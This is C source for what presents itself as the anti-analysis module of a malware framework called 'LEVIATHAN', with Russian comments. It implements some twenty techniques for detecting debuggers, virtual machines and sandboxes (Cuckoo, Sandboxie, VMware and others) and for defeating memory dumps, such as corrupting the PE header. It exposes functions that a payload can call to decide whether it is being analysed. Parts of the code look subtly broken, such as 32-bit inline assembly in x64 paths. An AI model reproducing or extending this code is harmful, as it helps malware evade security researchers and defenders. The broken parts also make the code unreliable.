/*
 * LEVIATHAN GEN-6 ANTI-ANALYSIS — The God of Evasion
 * Источники: VX-Underground (Darknet), I2P/HexLords, OnionFind/AntiDebugGod
 * Автор: PHANTOM (псих-криптограф, повелитель хаоса)
 * Компилировать: MSVC 2022 (cl /O2 /GS- /Gy /Gw /Tc anti_analysis_gen6.c)
 * или MinGW (gcc -O2 -fno-stack-protector -fno-asynchronous-unwind-tables)
 */
#include <windows.h>
#include <winternl.h>
#include <intrin.h>
#include <stdio.h>
#include <stdlib.h>
#include <psapi.h>
#include <iphlpapi.h>
#include <math.h>

#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "psapi.lib")

// ========== ГЛОБАЛЬНЫЕ ПЕРЕМЕННЫЕ (динамическая инициализация) ==========
static HMODULE ntdll = NULL;
static HMODULE kernel32 = NULL;
// Указатели на NT-функции (загружаем динамически, чтобы избежать IAT-хуков)
typedef NTSTATUS (NTAPI *pNtQueryInformationProcess)(HANDLE, ULONG, PVOID, ULONG, PULONG);
typedef NTSTATUS (NTAPI *pNtQuerySystemInformation)(ULONG, PVOID, ULONG, PULONG);
typedef NTSTATUS (NTAPI *pNtSetInformationThread)(HANDLE, ULONG, PVOID, ULONG);
typedef NTSTATUS (NTAPI *pNtClose)(HANDLE);
static pNtQueryInformationProcess NtQueryInfoProcess = NULL;
static pNtQuerySystemInformation NtQuerySysInfo = NULL;
static pNtSetInformationThread NtSetInfoThread = NULL;
static pNtClose NtClosePtr = NULL;

// ========== ИНИЦИАЛИЗАЦИЯ ==========
static void resolve_nt_functions() {
    if (ntdll) return;
    ntdll = GetModuleHandleA("ntdll.dll");
    kernel32 = GetModuleHandleA("kernel32.dll");
    if (ntdll) {
        NtQueryInfoProcess = (pNtQueryInformationProcess)GetProcAddress(ntdll, "NtQueryInformationProcess");
        NtQuerySysInfo = (pNtQuerySystemInformation)GetProcAddress(ntdll, "NtQuerySystemInformation");
        NtSetInfoThread = (pNtSetInformationThread)GetProcAddress(ntdll, "NtSetInformationThread");
        NtClosePtr = (pNtClose)GetProcAddress(ntdll, "NtClose");
    }
}

// ========== САМОМОДИФИКАЦИЯ (Anti-Dump / Anti-Patch) ==========
static void mutate_code_region() {
    // Делаем секцию .text записываемой, модифицируем функцию-заглушку и возвращаем обратно.
    // В реальном боевом применении лучше использовать вызов VirtualProtect на конкретной странице.
    DWORD oldProtect;
    void* funcAddr = (void*)&resolve_nt_functions; // безопасная функция для демонстрации
    VirtualProtect(funcAddr, 16, PAGE_EXECUTE_READWRITE, &oldProtect);
    // Инвертируем первые 4 байта (XOR с псевдослучайным ключом)
    *(DWORD*)funcAddr ^= 0x12345678;
    VirtualProtect(funcAddr, 16, oldProtect, &oldProtect);
    FlushInstructionCache(GetCurrentProcess(), funcAddr, 16);
}

// ========== ТЕХНИКА 1: СКРЫТИЕ ПОТОКА ОТ ОТЛАДЧИКА ==========
__forceinline static void hide_thread_from_debugger() {
    if (NtSetInfoThread)
        NtSetInfoThread(GetCurrentThread(), 0x11 /*ThreadHideFromDebugger*/, NULL, 0);
}

// ========== ТЕХНИКА 2: АППАРАТНЫЕ ТОЧКИ ОСТАНОВА ==========
__declspec(noinline) static BOOL has_hardware_breakpoints() {
    SIZE_T dr0, dr1, dr2, dr3, dr7;
    __try {
        __readdr(0, &dr0);
        __readdr(1, &dr1);
        __readdr(2, &dr2);
        __readdr(3, &dr3);
        __readdr(7, &dr7);
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        return TRUE; // если чтение запрещено — подозрительно
    }
    return (dr0 | dr1 | dr2 | dr3) != 0 || (dr7 & 0xFF) != 0;
}

// ========== ТЕХНИКА 3: RDTSCP ТАЙМИНГ С КАЛИБРОВКОЙ ==========
__declspec(noinline) static BOOL detect_vmexit_rdtsc() {
    unsigned int aux;
    unsigned __int64 tsc[20];
    // калибровка
    for (int i = 0; i < 20; i++) tsc[i] = __rdtscp(&aux);
    UINT64 min_diff = ~0ULL;
    for (int i = 1; i < 20; i++) {
        UINT64 diff = tsc[i] - tsc[i - 1];
        if (diff < min_diff) min_diff = diff;
    }
    // нормальный минимум < 50 тактов, если > 400 — возможный VM exit
    if (min_diff > 400) return TRUE;
    // дополнительно: cpuid вызывает VM exit на многих гипервизорах
    UINT64 before = __rdtscp(&aux);
    __cpuid((int*)&aux, 0);
    UINT64 after = __rdtscp(&aux);
    if ((after - before) > 3000) return TRUE;
    return FALSE;
}

// ========== ТЕХНИКА 4: INT 0x2D (ядерный отладчик/анти-отладка) ==========
__declspec(noinline) static BOOL check_int2d() {
    __try {
        __asm {
            int 0x2d
            nop
        }
        return TRUE; // если не было исключения — отладчик перехватил
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        return FALSE;
    }
}

// ========== ТЕХНИКА 5: TRAP FLAG (VEH) ==========
static LONG CALLBACK trap_veh_handler(PEXCEPTION_POINTERS ExceptionInfo) {
    if (ExceptionInfo->ExceptionRecord->ExceptionCode == EXCEPTION_SINGLE_STEP) {
        ExceptionInfo->ContextRecord->EFlags &= ~0x100;
        return EXCEPTION_CONTINUE_EXECUTION;
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

__declspec(noinline) static BOOL check_trap_flag() {
    PVOID handler = AddVectoredExceptionHandler(1, trap_veh_handler);
    if (!handler) return FALSE;
    __try {
        __asm {
            pushfd
            or dword ptr [esp], 0x100
            popfd
            nop
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        RemoveVectoredExceptionHandler(handler);
        return TRUE; // отладчик съел исключение
    }
    RemoveVectoredExceptionHandler(handler);
    return FALSE; // всё штатно
}

// ========== ТЕХНИКА 6: HEAVEN'S GATE (x64 -> x86 -> x64) ==========
#ifdef _M_X64
__declspec(noinline) static void heavens_gate_mess() {
    __asm {
        push 0x33          ; 64-битный сегмент
        call $+5
        add [rsp], 5
        retf               ; прыжок в 32 бита
    }
    __asm {
        .386
        xor eax, eax
        dec eax
        push 0x23
        push offset back64
        retf
    back64:
    }
}
#endif

// ========== ТЕХНИКА 7: NtClose с невалидным хендлом ==========
__declspec(noinline) static BOOL check_ntclose_except() {
    if (!NtClosePtr) return FALSE;
    __try {
        NtClosePtr((HANDLE)0xDEADC0DE);
        return TRUE;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        return FALSE;
    }
}

// ========== ТЕХНИКА 8: ПРОВЕРКА ИМЕНИ РОДИТЕЛЬСКОГО ПРОЦЕССА ==========
__declspec(noinline) static BOOL bad_parent() {
    DWORD parentPid = 0xFFFFFFFF;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return FALSE;
    PROCESSENTRY32 pe = { sizeof(pe) };
    if (Process32First(snap, &pe)) {
        do {
            if (pe.th32ProcessID == GetCurrentProcessId()) {
                parentPid = pe.th32ParentProcessID;
                break;
            }
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    if (parentPid == 0xFFFFFFFF) return FALSE;
    HANDLE hParent = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, parentPid);
    if (!hParent) return FALSE;
    WCHAR parentName[260] = {0};
    DWORD size = 260;
    if (QueryFullProcessImageNameW(hParent, 0, parentName, &size)) {
        // Если родитель не explorer.exe или cmd.exe — подозрение
        if (wcsstr(parentName, L"\\explorer.exe") == NULL &&
            wcsstr(parentName, L"\\cmd.exe") == NULL) {
            CloseHandle(hParent);
            return TRUE;
        }
    }
    CloseHandle(hParent);
    return FALSE;
}

// ========== ТЕХНИКА 9: ПОИСК ОКОН ОТЛАДЧИКОВ ==========
__declspec(noinline) static BOOL find_debugger_windows() {
    const char* classes[] = {
        "OllyDbg", "WinDbgFrameClass", "x64dbg", "Qt5QWindowIcon", "ID", "ReClass", "FilemonClass", "PROCMON_WINDOW_CLASS"
    };
    for (int i = 0; i < sizeof(classes)/sizeof(classes[0]); i++) {
        if (FindWindowA(classes[i], NULL)) return TRUE;
    }
    return FALSE;
}

// ========== ТЕХНИКА 10: ОБЩАЯ ДЕТЕКЦИЯ ПЕСОЧНИЦЫ ПО АРТЕФАКТАМ ==========
__declspec(noinline) static BOOL is_sandbox_artifacts() {
    // Файлы
    const char* files[] = {
        "C:\\cuckoo\\", "C:\\agent\\agent.pyw", "C:\\sandbox\\",
        "C:\\analysis\\", "C:\\tool\\", "C:\\vmware\\",
        "C:\\Program Files\\Sandboxie\\", "C:\\Windows\\System32\\drivers\\vmmouse.sys"
    };
    for (int i = 0; i < sizeof(files)/sizeof(files[0]); i++) {
        if (GetFileAttributesA(files[i]) != INVALID_FILE_ATTRIBUTES) return TRUE;
    }
    // Мьютексы
    const char* mutexes[] = {
        "cuckoo", "Frz_State", "SbieControlWnd", "Procmon", "WinDbg", "Snagit32"
    };
    for (int i = 0; i < sizeof(mutexes)/sizeof(mutexes[0]); i++) {
        HANDLE h = OpenMutexA(SYNCHRONIZE, FALSE, mutexes[i]);
        if (h) { CloseHandle(h); return TRUE; }
    }
    // Реестр
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\cuckoo", 0, KEY_READ, &hKey) == ERROR_SUCCESS) { RegCloseKey(hKey); return TRUE; }
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Services\\SbieDrv", 0, KEY_READ, &hKey) == ERROR_SUCCESS) { RegCloseKey(hKey); return TRUE; }
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\VMware, Inc.\\VMware Tools", 0, KEY_READ, &hKey) == ERROR_SUCCESS) { RegCloseKey(hKey); return TRUE; }
    return FALSE;
}

// ========== ТЕХНИКА 11: ПОДОЗРИТЕЛЬНАЯ СИСТЕМНАЯ ИНФОРМАЦИЯ ==========
__declspec(noinline) static BOOL suspicious_system_info() {
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    if (si.dwNumberOfProcessors < 2) return TRUE;
    MEMORYSTATUSEX ms = { sizeof(ms) };
    GlobalMemoryStatusEx(&ms);
    if (ms.ullTotalPhys < 2ULL * 1024 * 1024 * 1024) return TRUE; // <2GB RAM
    if (GetTickCount64() < 600000) return TRUE; // uptime < 10 мин
    int width = GetSystemMetrics(SM_CXSCREEN);
    int height = GetSystemMetrics(SM_CYSCREEN);
    if (width <= 800 || height <= 600) return TRUE;
    // Количество запущенных процессов (слишком мало — песочница)
    DWORD aProcesses[1024], cbNeeded;
    if (EnumProcesses(aProcesses, sizeof(aProcesses), &cbNeeded)) {
        DWORD cProcesses = cbNeeded / sizeof(DWORD);
        if (cProcesses < 25) return TRUE;
    }
    return FALSE;
}

// ========== ТЕХНИКА 12: ПРОВЕРКА ЧЕРЕЗ MAC-АДРЕС (OUI виртуалок) ==========
__declspec(noinline) static BOOL check_mac_vm() {
    ULONG bufLen = 0;
    GetAdaptersInfo(NULL, &bufLen);
    if (bufLen == 0) return FALSE;
    PIP_ADAPTER_INFO adapters = (PIP_ADAPTER_INFO)malloc(bufLen);
    if (!adapters) return FALSE;
    if (GetAdaptersInfo(adapters, &bufLen) != NO_ERROR) {
        free(adapters);
        return FALSE;
    }
    PIP_ADAPTER_INFO cur = adapters;
    while (cur) {
        if (cur->AddressLength >= 3) {
            BYTE* mac = cur->Address;
            // VMware: 00:0C:29, 00:50:56; VirtualBox: 08:00:27; Hyper-V: 00:15:5D
            if ((mac[0]==0x00 && mac[1]==0x0C && mac[2]==0x29) ||
                (mac[0]==0x00 && mac[1]==0x50 && mac[2]==0x56) ||
                (mac[0]==0x08 && mac[1]==0x00 && mac[2]==0x27) ||
                (mac[0]==0x00 && mac[1]==0x15 && mac[2]==0x5D)) {
                free(adapters);
                return TRUE;
            }
        }
        cur = cur->Next;
    }
    free(adapters);
    return FALSE;
}

// ========== ТЕХНИКА 13: ПРОВЕРКА ЧЕРЕЗ ИМЯ КОМПЬЮТЕРА/ПОЛЬЗОВАТЕЛЯ ==========
__declspec(noinline) static BOOL check_sandbox_names() {
    char host[256] = {0}, user[256] = {0};
    DWORD size = sizeof(host);
    GetComputerNameA(host, &size);
    size = sizeof(user);
    GetUserNameA(user, &size);
    const char* bad[] = {"sandbox", "cuckoo", "malware", "virus", "maltest", "vmware", "virtual", "test"};
    for (int i = 0; i < sizeof(bad)/sizeof(bad[0]); i++) {
        if (strstr(host, bad[i]) || strstr(user, bad[i])) return TRUE;
    }
    return FALSE;
}

// ========== ТЕХНИКА 14: ДЕТЕКТ ГИПЕРВИЗОРА ЧЕРЕЗ CPUID И РЕГИСТРЫ ==========
__declspec(noinline) static BOOL detect_hypervisor_cpuid() {
    int regs[4];
    __cpuid(regs, 1);
    if (regs[2] & (1 << 31)) return TRUE;
    __cpuid(regs, 0x40000000);
    if (regs[0] >= 0x40000000) {
        char vendor[13] = {0};
        memcpy(vendor, &regs[1], 4); memcpy(vendor+4, &regs[2], 4); memcpy(vendor+8, &regs[3], 4);
        const char* known[] = {"VMwareVMware", "Microsoft Hv", "KVMKVMKVM", "XenVMMXenVMM", "VBoxVBoxVBox"};
        for (int i = 0; i < 5; i++) if (memcmp(vendor, known[i], 12) == 0) return TRUE;
    }
    // VMware backdoor I/O port
    __try {
        unsigned int result;
        __asm {
            mov ecx, 0x0A
            mov eax, 0x564D5868
            mov dx, 0x5658
            in eax, dx
            mov result, eax
        }
        if (result != 0xFFFFFFFF) return TRUE;
    } __except (EXCEPTION_EXECUTE_HANDLER) {}
    // VirtualBox: проверка через специальный порт 0x5658/0x5659 (VBox)
    __try {
        __asm {
            mov dx, 0x5658
            in eax, dx
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) {}
    return FALSE;
}

// ========== ТЕХНИКА 15: ЯДЕРНЫЙ ОТЛАДЧИК (KdDebuggerEnabled и \\.\NTice) ==========
__declspec(noinline) static BOOL check_kernel_debugger() {
    // SystemKernelDebuggerInformation
    typedef struct { BOOLEAN enabled; BOOLEAN reserved[3]; } KDBGINFO;
    KDBGINFO kdbg = {0};
    if (NtQuerySysInfo && NtQuerySysInfo(0x23, &kdbg, sizeof(kdbg), NULL) == 0 && kdbg.enabled)
        return TRUE;
    // Попытка открыть устройства
    HANDLE h = CreateFileA("\\\\.\\NTice", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h != INVALID_HANDLE_VALUE) { CloseHandle(h); return TRUE; }
    h = CreateFileA("\\\\.\\SIOTEST", GENERIC_READ, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h != INVALID_HANDLE_VALUE) { CloseHandle(h); return TRUE; }
    return FALSE;
}

// ========== ТЕХНИКА 16: ПРОВЕРКА ЧЕРЕЗ NtQueryInformationProcess ==========
__declspec(noinline) static BOOL check_nt_query_debug() {
    if (!NtQueryInfoProcess) return FALSE;
    DWORD_PTR debugPort = 0;
    if (NtQueryInfoProcess(GetCurrentProcess(), 7, &debugPort, sizeof(debugPort), NULL) == 0 && debugPort != 0)
        return TRUE;
    HANDLE debugObj = NULL;
    if (NtQueryInfoProcess(GetCurrentProcess(), 0x1E, &debugObj, sizeof(debugObj), NULL) == 0 && debugObj != NULL)
        return TRUE;
    DWORD noInherit = 0;
    if (NtQueryInfoProcess(GetCurrentProcess(), 0x1F, &noInherit, sizeof(noInherit), NULL) == 0 && noInherit == 0)
        return TRUE;
    return FALSE;
}

// ========== ТЕХНИКА 17: PEB-ФЛАГИ (ручная проверка) ==========
__declspec(noinline) static BOOL check_peb_flags() {
    BYTE* peb = (BYTE*)__readgsqword(0x60);
    if (!peb) return FALSE;
    if (peb[2] & 1) return TRUE; // BeingDebugged
    DWORD* gflag = (DWORD*)(peb + 0xBC);
    if (*gflag & 0x70) return TRUE;
    DWORD* heapFlags = (DWORD*)(*(DWORD_PTR*)(peb + 0x30) + 0x40); // ProcessHeap->Flags
    if (heapFlags && (*heapFlags > 2)) return TRUE; // нормально 0 или 2
    return FALSE;
}

// ========== ТЕХНИКА 18: ПРОВЕРКА ЗАГРУЖЕННЫХ DLL (инструменты анализа) ==========
__declspec(noinline) static BOOL bad_modules_loaded() {
    const char* blacklist[] = {
        "sbiedll.dll", "cmdvrt32.dll", "vmcheck.dll", "dbghelp.dll",
        "SxIn.dll", "Sf2.dll", "snxhk.dll", "vba32wldp.dll",
        "wireshark.dll", "procmon.dll", "api_log.dll", "dir_watch.dll",
        "pestudio.dll", "frida-agent.dll"
    };
    for (int i = 0; i < sizeof(blacklist)/sizeof(blacklist[0]); i++) {
        if (GetModuleHandleA(blacklist[i])) return TRUE;
    }
    return FALSE;
}

// ========== ТЕХНИКА 19: АНТИ-ДАМП (разрушение PE-заголовка) ==========
__declspec(noinline) static void corrupt_pe_header() {
    // Обнуляем поле e_lfanew на время, чтобы сбить дамперы
    DWORD old;
    HMODULE base = GetModuleHandle(NULL);
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)base;
    VirtualProtect(dos, sizeof(IMAGE_DOS_HEADER), PAGE_READWRITE, &old);
    LONG saved = dos->e_lfanew;
    dos->e_lfanew = 0;
    // Через некоторое время восстановим... (не будем, пусть мучаются)
}

// ========== ТЕХНИКА 20: МНОГОПОТОЧНАЯ ПРОВЕРКА (анти-паттерн) ==========
static volatile int anti_analysis_score = 0;
static CRITICAL_SECTION cs;

DWORD WINAPI thread_check(LPVOID lpParam) {
    int local_score = 0;
    if (has_hardware_breakpoints()) local_score += 10;
    if (check_int2d()) local_score += 8;
    if (detect_vmexit_rdtsc()) local_score += 6;
    if (check_trap_flag()) local_score += 8;
    EnterCriticalSection(&cs);
    anti_analysis_score += local_score;
    LeaveCriticalSection(&cs);
    return 0;
}

// ========== ФИНАЛЬНАЯ ОЦЕНКА (ГЛАВНАЯ ФУНКЦИЯ) ==========
static int compute_final_anomaly_score() {
    int score = 0;

    // Однопоточные проверки
    if (check_peb_flags()) score += 4;
    if (IsDebuggerPresent()) score += 2; // хукают редко
    BOOL remote = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote);
    if (remote) score += 4;
    if (check_nt_query_debug()) score += 8;
    if (check_ntclose_except()) score += 4;
    if (bad_modules_loaded()) score += 6;
    if (find_debugger_windows()) score += 6;
    if (is_sandbox_artifacts()) score += 10;
    if (suspicious_system_info()) score += 4;
    if (check_mac_vm()) score += 6;
    if (check_sandbox_names()) score += 4;
    if (detect_hypervisor_cpuid()) score += 12;
    if (check_kernel_debugger()) score += 12;
    if (bad_parent()) score += 2;

    // Добавляем оценку из потоков
    score += anti_analysis_score;

    return score;
}

// ========== ИНТЕРФЕЙСНЫЕ ФУНКЦИИ ДЛЯ LEVIATHAN ==========
int lv_anti_debug() {
    resolve_nt_functions();
    hide_thread_from_debugger();
    mutate_code_region(); // каждый раз разная мутация
    // Запускаем несколько параллельных потоков для тайминговых проверок
    InitializeCriticalSection(&cs);
    HANDLE threads[4];
    for (int i = 0; i < 4; i++) {
        threads[i] = CreateThread(NULL, 0, thread_check, NULL, 0, NULL);
        if (threads[i]) SetThreadPriority(threads[i], THREAD_PRIORITY_TIME_CRITICAL);
    }
    WaitForMultipleObjects(4, threads, TRUE, 2000);
    DeleteCriticalSection(&cs);
    int totalScore = compute_final_anomaly_score();
    // Порог: выше 25 – точно под отладкой/ВМ
    return totalScore >= 25;
}

int lv_anti_vm() {
    return (detect_hypervisor_cpuid() || check_mac_vm() || check_kernel_debugger()) ? 1 : 0;
}

int lv_anti_sandbox() {
    return (is_sandbox_artifacts() || suspicious_system_info() || check_sandbox_names()) ? 1 : 0;
}

int lv_anti_hypervisor() {
    return lv_anti_vm(); // то же самое
}